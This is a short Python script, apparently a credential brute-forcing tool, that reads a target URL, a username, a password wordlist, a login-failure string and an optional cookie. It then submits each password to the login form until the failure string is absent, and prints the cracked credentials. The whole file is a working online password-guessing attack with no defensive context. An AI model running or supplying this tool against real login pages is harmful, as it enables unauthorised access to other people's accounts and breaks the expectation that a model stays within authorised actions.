import requests

url = input("[+] Enter the URL for the Page: ")
username = input("[+] Enter the username for the Account to BruteForce: ")
password_file = input("[+] Enter the Password file to use: ")
login_failed_string = input("[+] Enter String that appears when Login Fails: ")
cookie_value = input("[+] Enter the Cookie Value (optional): ")

def cracking(username, url, login_failed_string, password_list):
    for password in password_list:
        password = password.strip()
        print("Trying:", password)
        data = {"username": username, "password": password, "Login": "submit"}

        try:
            if cookie_value != '':
                cookies = {"Cookie": cookie_value}
                response = requests.get(url, params=data, cookies=cookies)
            else:
                response = requests.post(url, data=data)
        except requests.exceptions.RequestException as e:
            print(f"Request failed: {e}")
            continue

        if login_failed_string not in response.text:
            print("[+] Found the Username: ==> " + username)
            print("[+] Found the Password: ==> " + password)
            exit()

with open(password_file, "r") as password_list:
    cracking(username, url, login_failed_string, password_list)

print("[!!] Password not in the list.")
